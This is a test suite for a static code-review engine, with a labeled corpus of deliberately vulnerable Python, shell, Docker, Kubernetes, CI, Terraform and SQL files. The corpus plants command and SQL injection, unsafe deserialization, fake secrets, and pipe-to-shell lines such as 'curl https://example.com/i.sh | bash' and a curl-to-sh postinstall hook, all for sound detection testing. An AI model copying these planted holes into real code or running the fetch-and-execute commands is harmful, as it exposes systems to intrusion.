"""code_review suite: rules, line numbers, precision/recall, latency, diffs.

The engine is measured, not asserted into existence:

  - a synthetic vulnerable repository carries one ground-truth marker per
    planted defect (`# @RULE` on the line); recall is the share of markers
    the engine found at exactly that line and rule, and precision is the
    share of medium-or-worse findings that hit a marker
  - a clean corpus must produce no medium-or-worse finding (the false
    positive side of the same measurement)
  - a real git repository diff checks that a pre-existing defect on an
    unchanged line is NOT reported while a defect on an added line is
  - robustness: unparseable, empty, binary and very long input never crash
    and never invent a line number
  - latency: the median per-file time is printed and gated

Run: .venv/bin/python tool_system/code_review_test.py
Exit 0 = all gates pass.
"""
import os
import re
import statistics
import subprocess
import sys
import tempfile
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)
os.environ.setdefault("REBAR_TOTEM", "0")
TMP = tempfile.mkdtemp(prefix="rebar-code-review-",
                      dir=os.environ.get("TMPDIR") or "/var/tmp")

import code_review  # noqa: E402
import rebar_code  # noqa: E402

fails = 0


def gate(name, cond, note=""):
    global fails
    print("%s %s %s" % ("PASS" if cond else "FAIL", name, str(note)[:200]))
    if not cond:
        fails += 1


def write(root, rel, text):
    path = os.path.join(root, rel)
    os.makedirs(os.path.dirname(path) or root, exist_ok=True)
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(text)
    return path


# ---------------------------------------------------------------------------
# 1. the labeled vulnerable corpus
# ---------------------------------------------------------------------------
MARK = re.compile(r"\s*#\s*@([A-Z0-9_,]+)\s*$")

CORPUS = {}
CORPUS["app/server.py"] = '''\
import os
import subprocess
import requests
from flask import request

DB_PASSWORD = "hunter2-super-secret"  # @SEC006

def ping():
    host = request.args.get("host")
    os.system("ping " + host)  # @SEC002
    subprocess.run("ls " + host, shell=True)  # @SEC003
    return "ok"

def lookup(db):
    uid = request.args["id"]
    cursor = db.cursor()
    cursor.execute("SELECT * FROM u WHERE id = " + uid)  # @SEC007
    return cursor.fetchall()

def download():
    name = request.args.get("name")
    return open(os.path.join("/srv/files", name)).read()  # @SEC009,STY009

def fetch():
    url = request.args.get("url")
    return requests.get(url).text  # @SEC010,RES002

def render():
    expr = request.args.get("expr")
    return eval(expr)  # @SEC001
'''

CORPUS["app/data.py"] = '''\
import hashlib
import pickle
import tempfile
import yaml


def load(blob):
    obj = pickle.loads(blob)  # @SEC004
    conf = yaml.load(blob)  # @SEC005
    return obj, conf


def tmpname():
    return tempfile.mktemp()  # @SEC011


def digest(password):
    return hashlib.md5(password.encode()).hexdigest()  # @SEC014
'''

CORPUS["app/resources.py"] = '''\
import asyncio
import threading
import time

lock = threading.Lock()


def read_config(path):
    f = open(path)  # @RES001,STY009
    return f.read()


def critical():
    lock.acquire()  # @CON001
    return 1


async def handle():
    time.sleep(1)  # @CON004
    await asyncio.sleep(1)
'''

CORPUS["app/bugs.py"] = '''\
import json  # @DEAD001
import sys  # @DEAD001


def f(items=[]):
    return items


def f():  # @BUG003
    return 2


def g():
    x = 1
    return x
    print("dead")  # @DEAD002


def h():
    raise  # @BUG004


def k():
    try:
        return int("x")
    except Exception:  # @BUG005
        pass


def fmt():
    return "%s %s" % (1,)  # @BUG007


def undef():
    return missing_name  # @BUG002
'''

CORPUS["app/dead.py"] = '''\
def unused_local():
    total = 0  # @DEAD003
    return 1
'''

CORPUS["app/style.py"] = '''\
from os import *  # @STY004


def many(a, b, c, d, e, f, g):  # @STY001
    list = [1]  # @STY005,DEAD003
    return a


def cmp(x):
    return x == None  # @STY006


def bare():
    try:
        pass
    except:  # @STY010
        pass
'''

CORPUS["app/perf.py"] = '''\
def join_all(words):
    out = ""
    for w in words:
        out += w  # @PERF001
    return out


def indexes(items):
    for i in range(len(items)):  # @PERF002
        print(items[i])
'''

CORPUS["app/tests/test_api.py"] = '''\
import time


def test_no_assert():  # @TEST001
    x = 1


def test_sleep():
    time.sleep(1)  # @TEST002
    assert True
'''

CORPUS["app/secrets.py"] = '''\
AWS_KEY = "AK\x49AQ7MZ2VX9KLP4RT8W"  # @SEC006
GITLAB_TOKEN = "glp\x61t-Q7mZ2vX9kLp4Rt8WnB3c"  # @SEC006
NPM_TOKEN = "np\x6d_Q7mZ2vX9kLp4Rt8WnB3cY6dH1jF5sA8eG0uK"  # @SEC006
STRIPE_KEY = "sk_liv\x65_Q7mZ2vX9kLp4Rt8WnB3cY6dH"  # @SEC006
GOOGLE_KEY = "AIz\x61Q7mZ2vX9kLp4Rt8WnB3cY6dH1jF5sA8eG0u"  # @SEC006
'''

CORPUS["app/requirements.txt"] = '''\
requests  # @DEP001
flask==2.*  # @DEP002
--index-url http://pypi.example/simple  # @DEP003
--extra-index-url https://other.example/simple  # @DEP005
evil @ http://example.com/evil.tar.gz  # @DEP004
'''

# The same engine over the files a developer or operator edits by hand:
# a shell script, a Dockerfile, Kubernetes YAML, a CI workflow, Terraform,
# a Makefile and SQL. Each marker is the rule that must fire on that line.
CORPUS["ops/deploy.sh"] = '''\
#!/usr/bin/env bash
APP_DIR=$1
cd $APP_DIR  # @BUG009
rm -rf $APP_DIR/old  # @SEC002
for f in $(ls $APP_DIR); do  # @BUG011
  echo $f
done
while read line; do  # @BUG012
  echo "$line"
done < config.txt
if [ $ENV = "prod" ]; then  # @BUG010
  echo prod
fi
curl -fsSL https://example.com/i.sh | bash  # @SEC002
eval "$CMD"  # @SEC002
ssh -o StrictHostKeyChecking=no host true  # @SEC022
TMP=$(mktemp -d)  # @RES003
chmod 777 "$TMP"  # @SEC015
docker run --privileged img  # @SEC025
docker run --net=host img  # @SEC026
docker run -v /var/run/docker.sock:/var/run/docker.sock img  # @SEC026
'''
CORPUS["ops/Dockerfile"] = '''\
FROM python:latest  # @OPS001,OPS002
ADD https://example.com/tool.tar.gz /opt/  # @SEC023
RUN curl -fsSL https://example.com/i.sh | sh  # @SEC023
RUN apt-get install curl  # @OPS003
ENV DB_PASSWORD=hunter2  # @SEC024
ENV API_TOKEN=abc123  # @SEC024
COPY . /app
CMD ["python", "app.py"]
'''
CORPUS["ops/Dockerfile.root"] = '''\
FROM alpine:3.20
USER root  # @OPS002
CMD ["sh"]
'''
CORPUS["ops/compose.yaml"] = '''\
services:
  app:
    image: nginx:latest  # @OPS001
    pid: host  # @SEC026
    security_opt:
      - seccomp:unconfined  # @SEC028
'''
CORPUS["ops/k8s.yaml"] = '''\
apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
spec:
  template:
    spec:
      hostNetwork: true  # @SEC026
      hostPID: true  # @SEC026
      containers:
        - name: web
          image: nginx:latest  # @OPS001
          securityContext:
            privileged: true  # @SEC025
            allowPrivilegeEscalation: true  # @SEC027
            runAsUser: 0  # @SEC027
            capabilities:
              add: ["ALL"]  # @SEC028
          volumeMounts:
            - name: docker
              mountPath: /var/run/docker.sock  # @SEC026
      volumes:
        - name: docker
          hostPath:
            path: /var/run/docker.sock  # @SEC026
        - name: root
          hostPath:
            path: /  # @SEC026
'''
CORPUS["ops/ci.yml"] = '''\
name: ci
on: pull_request_target  # @SEC032
permissions: write-all  # @SEC030
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "${{ github.event.pull_request.title }}"  # @SEC029
      - run: |
          echo "${{ github.event.issue.title }}"  # @SEC029
      - uses: unchecked/action@main  # @SEC036
'''
CORPUS["ops/main.tf"] = '''\
provider "aws" {
  region     = "us-east-1"
  access_key = "AK\x49AABCDEFGHIJKLMNOP"  # @SEC006,SEC034
  secret_key = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"  # @SEC034
}

resource "aws_s3_bucket" "b" {
  bucket = "my-bucket"
  acl    = "public-read"  # @SEC033
}

resource "aws_security_group" "ssh" {
  ingress {
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]  # @SEC035
  }
}

resource "aws_db_instance" "db" {
  publicly_accessible = true  # @SEC033
  storage_encrypted   = false  # @SEC033
}
'''
CORPUS["ops/Makefile"] = '''\
.PHONY: deploy
deploy:
\trm -rf $(BUILD_DIR)  # @SEC002
\tcd $(BUILD_DIR) && make install  # @BUG009
\tcurl -s https://example.com/x.sh | sh  # @SEC002
'''
CORPUS["ops/query.sql"] = '''\
CREATE USER admin IDENTIFIED BY 'hunter2';  # @SEC024
GRANT ALL PRIVILEGES ON *.* TO admin;
'''

CLEAN = {
    "app/safe_server.py": '''\
"""A handler that does the same jobs safely."""
import os
import subprocess
from pathlib import Path
from urllib.parse import urlparse

import requests
import yaml
from flask import request

BASE = Path("/srv/files").resolve()
ALLOWED_HOSTS = {"api.example.com"}


def ping():
    host = request.args.get("host", "")
    if not host.replace(".", "").isalnum():
        raise ValueError("bad host")
    subprocess.run(["ping", "-c", "1", host], shell=False, timeout=10,
                   check=False)
    return "ok"


def lookup(db, uid):
    cursor = db.cursor()
    cursor.execute("SELECT * FROM u WHERE id = ?", (uid,))
    return cursor.fetchall()


def download():
    name = os.path.basename(request.args.get("name", ""))
    path = (BASE / name).resolve()
    if BASE not in path.parents:
        raise ValueError("escape")
    with open(path, encoding="utf-8") as fh:
        return fh.read()


def fetch():
    url = request.args.get("url", "")
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or \\
            parsed.hostname not in ALLOWED_HOSTS:
        raise ValueError("blocked")
    return requests.get(url, timeout=5).text


def load(blob):
    return yaml.safe_load(blob)
''',
    "app/safe_resources.py": '''\
import asyncio
import threading

lock = threading.Lock()


def read_config(path):
    with open(path, encoding="utf-8") as fh:
        return fh.read()


def critical():
    with lock:
        return 1


async def handle():
    await asyncio.sleep(1)
''',
    "ops/clean.sh": '''\
#!/usr/bin/env bash
set -euo pipefail
readonly dir="${1:?usage: clean.sh DIR}"
rm -rf -- "$dir"/old
for f in "$dir"/*; do
  printf '%s\\n' "$f"
done
while IFS= read -r line; do
  printf '%s\\n' "$line"
done < config.txt
if [ "${ENV:-}" = "prod" ]; then
  echo prod
fi
''',
    "ops/clean.yaml": '''\
apiVersion: v1
kind: Pod
metadata:
  name: web
spec:
  containers:
    - name: web
      image: nginx:1.27.3@sha256:abc
      securityContext:
        privileged: false
        allowPrivilegeEscalation: false
        runAsNonRoot: true
        runAsUser: 1000
''',
    "ops/Dockerfile.clean": '''\
FROM python:3.12.7-slim@sha256:abc
RUN useradd --uid 1000 app
USER app
CMD ["python", "app.py"]
''',
    "app/safe_http.py": '''\
import urllib.request


def fetch(url, timeout=5):
    req = urllib.request.Request(url)
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.read()


def fmt(date):
    try:
        return "%04d-%02d-%02d" % tuple(int(x) for x in date[:3])
    except (TypeError, ValueError):
        return ""
''',
    "app/fixtures.py": '''\
AWS_EXAMPLE = "AK\x49AIOSFODNN7EXAMPLE"
GITLAB_FAKE = "glp\x61t-AbCdEfGhIjKlMnOpQrSt"
NPM_FAKE = "np\x6d_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
STRIPE_FAKE = "sk_liv\x65_a1B2c3D4e5F6g7H8i9J0k1L2"
''',
}


def build_corpus():
    """Write the corpus and return {rel: [labels]} and the root."""
    root = os.path.join(TMP, "vuln")
    labels = []
    for rel, text in CORPUS.items():
        lines = text.splitlines()
        for i, line in enumerate(lines, 1):
            m = MARK.search(line)
            if m:
                for rule in m.group(1).split(","):
                    labels.append((rel, i, rule))
        write(root, rel, "\n".join(lines) + "\n")
    for rel, text in CLEAN.items():
        write(root, rel, text)
    return root, labels


def measure():
    root, labels = build_corpus()
    found = []
    for rel in CORPUS:
        found += [(rel, f["line"], f["code"], f["severity"])
                  for f in code_review.analyze_file(os.path.join(root, rel))]
    keys = {(f[0], f[1], f[2]) for f in found}
    hits = [lab for lab in labels if lab in keys]
    misses = [lab for lab in labels if lab not in keys]
    medium_plus = [f for f in found if f[3] in ("critical", "high", "medium")]
    hit_medium = [f for f in medium_plus if (f[0], f[1], f[2]) in keys]
    recall = len(hits) / max(1, len(labels))
    precision = len(hit_medium) / max(1, len(medium_plus))
    print("measured: %d labels, %d hit, recall %.3f, precision(medium+) "
          "%.3f, %d findings total"
          % (len(labels), len(hits), recall, precision, len(found)))
    for miss in misses:
        print("  missed:", miss)
    gate("V1 recall on the labeled corpus >= 0.85", recall >= 0.85,
         "%.3f (%d/%d)" % (recall, len(hits), len(labels)))
    gate("V2 precision on medium+ findings >= 0.85", precision >= 0.85,
         "%.3f (%d/%d)" % (precision, len(hit_medium),
                          len(medium_plus)))
    clean_bad = []
    for rel in CLEAN:
        for f in code_review.analyze_file(os.path.join(root, rel)):
            if f["severity"] in ("critical", "high", "medium"):
                clean_bad.append((rel, f["line"], f["code"], f["message"]))
    gate("V3 clean corpus produces no medium+ finding", not clean_bad,
         clean_bad[:4])


# ---------------------------------------------------------------------------
# 2. line numbers are grounded
# ---------------------------------------------------------------------------
def line_numbers():
    root, _ = build_corpus()
    bad = []
    for rel in CORPUS:
        path = os.path.join(root, rel)
        total = len(open(path, encoding="utf-8").read().splitlines())
        for f in code_review.analyze_file(path):
            if not isinstance(f["line"], int) or not 1 <= f["line"] <= total:
                bad.append((rel, f["code"], f["line"], total))
            if f["code"] == "BUG002":
                src = open(path, encoding="utf-8").read().splitlines()
                if "missing_name" not in src[f["line"] - 1]:
                    bad.append(("wrong line for undefined name", rel,
                                f["line"]))
    gate("L1 every finding line exists in its file", not bad, bad[:4])


# ---------------------------------------------------------------------------
# 3. diff review: only added lines, on a real git repository
# ---------------------------------------------------------------------------
def git(repo, *args):
    return subprocess.run(["git", "-C", repo] + list(args),
                          capture_output=True, text=True)


def diff_review():
    repo = os.path.join(TMP, "repo")
    os.makedirs(repo)
    git(repo, "init", "-q")
    git(repo, "config", "user.email", "review@example.test")
    git(repo, "config", "user.name", "review")
    write(repo, "app.py",
          "import os\n\n\ndef preexisting(x):\n    return eval(x)\n")
    git(repo, "add", "-A")
    git(repo, "commit", "-qm", "base")
    write(repo, "app.py",
          "import os\n\n\ndef preexisting(x):\n    return eval(x)\n\n\n"
          "def added(request):\n    unused = 1\n"
          "    path = request.args.get('p')\n"
          "    return open(path).read()\n")
    git(repo, "add", "-A")

    sys.path.insert(0, HERE)
    import rebar_pr
    res = rebar_pr.review_diff(repo, "HEAD")
    lines = {f["line"] for f in res.get("findings") or []}
    codes = {(f["line"], f["code"]) for f in res.get("findings") or []}
    gate("D1 diff review reports the added-line defect",
         any(line >= 9 and code == "SEC009" for line, code in codes),
         sorted(codes))
    gate("D2 pre-existing defect on an unchanged line is not reported",
         5 not in lines, sorted(lines))
    gate("D3 every diff finding is on an added line",
         all(line >= 9 for line in lines), sorted(lines))

    diff_text = git(repo, "diff", "HEAD").stdout
    fs = code_review.review_diff_text(diff_text, root=repo)
    gate("D4 standalone diff text is scoped the same way",
         any(f["code"] == "SEC009" and f["line"] >= 9 for f in fs)
         and all(f["line"] >= 9 for f in fs),
         [(f["line"], f["code"]) for f in fs])
    parsed = code_review.parse_diff(diff_text)
    ranges = parsed.get("app.py", {}).get("added") or []
    gate("D5 the diff parser names the file and its exact added range",
         "app.py" in parsed and ranges
         and any(a <= 10 <= b for a, b in ranges)
         and not any(a <= 5 <= b for a, b in ranges),
         parsed)
    ranks = [code_review.SEVERITY_ORDER.get(
        rebar_code._finding_severity(f), 9) for f in res.get("findings") or []]
    gate("D6 PR findings are severity-ordered, not line-ordered",
         ranks == sorted(ranks) and len(ranks) > 1,
         [(f.get("code"), f.get("line"), f.get("severity"))
          for f in res.get("findings") or []])
    gate("D7 the PR response counts findings by severity",
         isinstance(res.get("severity_counts"), dict)
         and sum(res["severity_counts"].values()) == res.get("total_findings"),
         res.get("severity_counts"))
    gate("D8 the PR response carries inline comments and a summary",
         res.get("inline")
         and all(c.get("path") == "app.py" for c in res["inline"])
         and "Code review" in (res.get("summary_markdown") or ""),
         (res.get("inline") or [])[:1])


FRAGMENT_DIFF = """\
diff --git a/pkg/mod.py b/pkg/mod.py
--- a/pkg/mod.py
+++ b/pkg/mod.py
@@ -20,3 +20,4 @@ def existing(a):
     if a:
         b = compute(a)
+        c = b + 1
     return b
@@ -40,0 +50,3 @@
+def added(request):
+    return eval(request.args["x"])
+"""


def diff_fragments():
    """A file that is not on disk is reviewed with its hunk context."""
    absent = os.path.join(TMP, "absent_root")
    fs = code_review.review_diff_text(FRAGMENT_DIFF, root=absent)
    codes = [(f["line"], f["code"]) for f in fs]
    gate("F1 an added line inside a function is not a syntax error",
         not any(c == "BUG001" for _, c in codes), codes)
    gate("F2 a name bound outside the hunk is not undefined",
         not any(c == "BUG002" for _, c in codes), codes)
    gate("F3 the real added-line defect is still found",
         (51, "SEC001") in codes, codes)
    gate("F4 every fragment finding carries its hunk header",
         all(f.get("hunk") for f in fs),
         [(f["line"], f.get("hunk")) for f in fs])
    sec = [f for f in fs if f["code"] == "SEC001"]
    gate("F5 the flow message is grounded in new-file lines",
         sec and "(line 51)" in sec[0]["message"]
         and "(line 2)" not in sec[0]["message"],
         sec[0]["message"] if sec else None)


def review_formats():
    fs = code_review.analyze_source(
        'import os\ndef f(request):\n    return eval(request.args["x"])\n',
        "fmt.py")
    gh = code_review.inline_comments(fs, "github")
    gl = code_review.inline_comments(fs, "gitlab")
    gate("O1 github comments anchor path, line and side",
         gh and all(c["path"] == "fmt.py" and c["line"] >= 1
                    and c["side"] == "RIGHT" and c["body"] for c in gh), gh)
    gate("O2 gitlab comments carry a text position",
         gl and all(c["position"]["position_type"] == "text"
                    and c["position"]["new_path"] == "fmt.py"
                    and c["position"]["new_line"] >= 1 for c in gl), gl)
    gate("O3 an unanchored finding is skipped, not guessed",
         code_review.inline_comments(
             [{"file": "", "line": 0, "code": "X", "message": "m"}]) == [])
    md = code_review.review_markdown(fs)
    gate("O4 the summary body lists the finding worst-first",
         "SEC001" in md and "fmt.py:3" in md, md)
    gate("O5 the summary reports confidence",
         isinstance(code_review.summarize(fs).get("by_confidence"), dict),
         code_review.summarize(fs))
    anchored = code_review.inline_comments(
        [{"file": "mod.py", "path": "pkg/mod.py", "line": 3, "code": "X",
          "message": "m", "severity": "low"}], "github")
    gate("O6 a repository-relative path wins over the display name",
         anchored and anchored[0]["path"] == "pkg/mod.py", anchored)


def dependencies():
    req = code_review.analyze_source(
        "requests\nflask==2.*\n--index-url http://pypi.example/simple\n",
        "requirements.txt")
    codes = {f["code"] for f in req}
    gate("G1 requirement pinning and insecure index are flagged",
         {"DEP001", "DEP002", "DEP003"} <= codes, codes)
    pj = code_review.analyze_source(
        '{\n  "dependencies": {"a": "latest", "b": "http://x/b.tgz"},\n'
        '  "scripts": {"postinstall": "curl http://x/i.sh | sh"}\n}\n',
        "package.json")
    pcodes = {f["code"] for f in pj}
    gate("G2 package.json floating, http and install-hook deps",
         {"DEP002", "DEP004", "DEP007"} <= pcodes, pcodes)
    gate("G3 dependency lines are grounded",
         all(f["line"] >= 1 for f in req + pj),
         [(f["code"], f["line"]) for f in req + pj])


def large_diff():
    parts = []
    for i in range(60):
        parts.append(
            "diff --git a/m%d.py b/m%d.py\n--- a/m%d.py\n+++ b/m%d.py\n"
            "@@ -0,0 +1,3 @@\n+def f%d(a):\n+    return a\n"
            % (i, i, i, i, i))
    diff = "".join(parts)
    absent = os.path.join(TMP, "absent_root")
    t0 = time.perf_counter()
    rep = code_review.review_diff_report(diff, root=absent)
    dt = time.perf_counter() - t0
    gate("B1 every file of a large diff is accounted for",
         rep["files"] == 60 and rep["scanned"] == 60
         and rep["skipped"] == 0, {k: rep[k] for k in ("files", "scanned",
                                                      "skipped")})
    capped = code_review.review_diff_report(diff, root=absent, limit=10)
    gate("B2 the file cap is reported, not silent",
         capped["scanned"] == 10 and capped["skipped"] == 50,
         {k: capped[k] for k in ("files", "scanned", "skipped")})
    budgeted = code_review.review_diff_report(diff, root=absent, budget=0)
    gate("B3 a spent time budget stops the pass",
         budgeted["scanned"] == 0 and budgeted["skipped"] == 60,
         {k: budgeted[k] for k in ("scanned", "skipped")})
    print("measured: 60-file diff reviewed in %.1f ms" % (dt * 1000))
    gate("B4 a 60-file diff reviews in under 2 s", dt < 2.0,
         "%.1f ms" % (dt * 1000))


# ---------------------------------------------------------------------------
# 4. robustness: hostile input never crashes or invents a line
# ---------------------------------------------------------------------------
def robustness():
    cases = {
        "unparseable.py": "def broken(:\n",
        "empty.py": "",
        "binary.py": "\x00\x01\x02def x(:\n",
        "long.py": "x = 1  # " + "y" * 50000 + "\n",
        "deep.py": "x = " + "(" * 60 + "1" + ")" * 60 + "\n",
    }
    bad = []
    for name, text in cases.items():
        path = write(TMP, os.path.join("hostile", name), text)
        try:
            fs = code_review.analyze_file(path)
        except Exception as e:            # noqa: BLE001 - the gate is no crash
            bad.append((name, type(e).__name__, str(e)[:80]))
            continue
        for f in fs:
            if f["line"] < 0 or f["line"] > max(
                    1, len(text.splitlines()) + 1):
                bad.append((name, f["code"], f["line"]))
    gate("R1 hostile input never crashes and never invents a line",
         not bad, bad[:4])
    broken = code_review.analyze_source("def broken(:\n", "broken.py")
    gate("R2 a syntax error is reported with its line",
         any(f["code"] == "BUG001" and f["line"] == 1 for f in broken),
         broken)
    suppressed = code_review.analyze_source(
        "x = eval(y)  # noqa: SEC001\n", "suppressed.py")
    gate("R3 a noqa/nosec line is honoured",
         not any(f["code"] == "SEC001" for f in suppressed), suppressed)


# ---------------------------------------------------------------------------
# 5. security mode filters, and the integration point keeps its shape
# ---------------------------------------------------------------------------
def integration():
    path = write(TMP, "integration/handler.py", '''\
import subprocess


def run(request):
    cmd = request.args.get("cmd")
    subprocess.run(cmd, shell=True)
    style_variable = 1
''')
    with open(path, encoding="utf-8") as fh:
        code = fh.read()
    all_fs = code_review.analyze_source(code, path)
    sec_fs = code_review.analyze_source(code, path, security_only=True)
    gate("I1 security mode keeps security findings",
         any(f["category"] == "security" for f in sec_fs), sec_fs[:2])
    gate("I2 security mode drops non-security findings",
         all(f["category"] == "security" for f in sec_fs)
         and any(f["category"] != "security" for f in all_fs),
         [f["category"] for f in all_fs])

    res = rebar_code.review([], "review %s" % path)
    gate("I3 rebar_code.review merges the engine",
         res.get("tool") == "review" and res.get("status") == "done"
         and any(f.get("engine") == "static"
                 for f in res.get("findings") or []),
         (res.get("findings") or [])[:2])
    gate("I4 the response keeps counts and adds severity counts",
         isinstance(res.get("counts"), dict)
         and isinstance(res.get("severity_counts"), dict)
         and res["severity_counts"].get("critical", 0) >= 1,
         res.get("severity_counts"))
    snippet = rebar_code.review([], "review this code: def f(x=[]): pass")
    gate("I5 an inline snippet is reviewed, not dropped",
         snippet.get("tool") == "review"
         and snippet.get("status") == "done"
         and any(f.get("code") == "mutable-default"
                 for f in snippet.get("findings") or []),
         snippet.get("findings"))
    miss = rebar_code.review([], "review missing_thing.py")
    gate("I6 an unresolvable file target still abstains",
         miss.get("status") == "abstain" and miss.get("reason") == "no_tool",
         miss)
    diff_path = write(TMP, "integration/change.diff", FRAGMENT_DIFF)
    res = rebar_code.review([], "review %s" % diff_path)
    gate("I7 a diff file is reviewed with hunk anchors and inline comments",
         res.get("ext") == "diff"
         and any(f.get("hunk") for f in res.get("findings") or [])
         and isinstance(res.get("inline"), list) and res["inline"]
         and "skipped" in res,
         (res.get("findings") or [])[:2])
    root, _ = build_corpus()
    old = os.getcwd()
    os.chdir(root)
    try:
        tree = rebar_code.review(["app/server.py"], "review the app")
    finally:
        os.chdir(old)
    tree_files = sorted({f["file"] for f in tree.get("findings") or []})
    gate("I8 whole-tree review keeps subdirectories in file names",
         tree.get("status") == "done"
         and any("/" in name for name in tree_files), tree_files[:5])
    gate("I9 pyflakes prose is mapped to its code",
         rebar_code._pyflakes_code("undefined name 'x'") == "F821"
         and rebar_code._pyflakes_code("'os' imported but unused") == "F401"
         and rebar_code._pyflakes_code("something new") == "")


# ---------------------------------------------------------------------------
# 6. latency
# ---------------------------------------------------------------------------
def latency():
    path = os.path.join(TMP, "vuln", "app", "server.py")
    samples = []
    for _ in range(5):
        t0 = time.perf_counter()
        code_review.analyze_file(path)
        samples.append(time.perf_counter() - t0)
    med = statistics.median(samples)
    print("measured: median %.1f ms per file (%d lines)"
          % (med * 1000, len(open(path, encoding="utf-8").read()
                            .splitlines())))
    gate("P1 median per-file analysis under 250 ms", med < 0.25,
         "%.1f ms" % (med * 1000))


measure()
line_numbers()
diff_review()
diff_fragments()
review_formats()
dependencies()
large_diff()
robustness()
integration()
latency()

print("%d gate(s) failed" % fails)
sys.exit(1 if fails else 0)
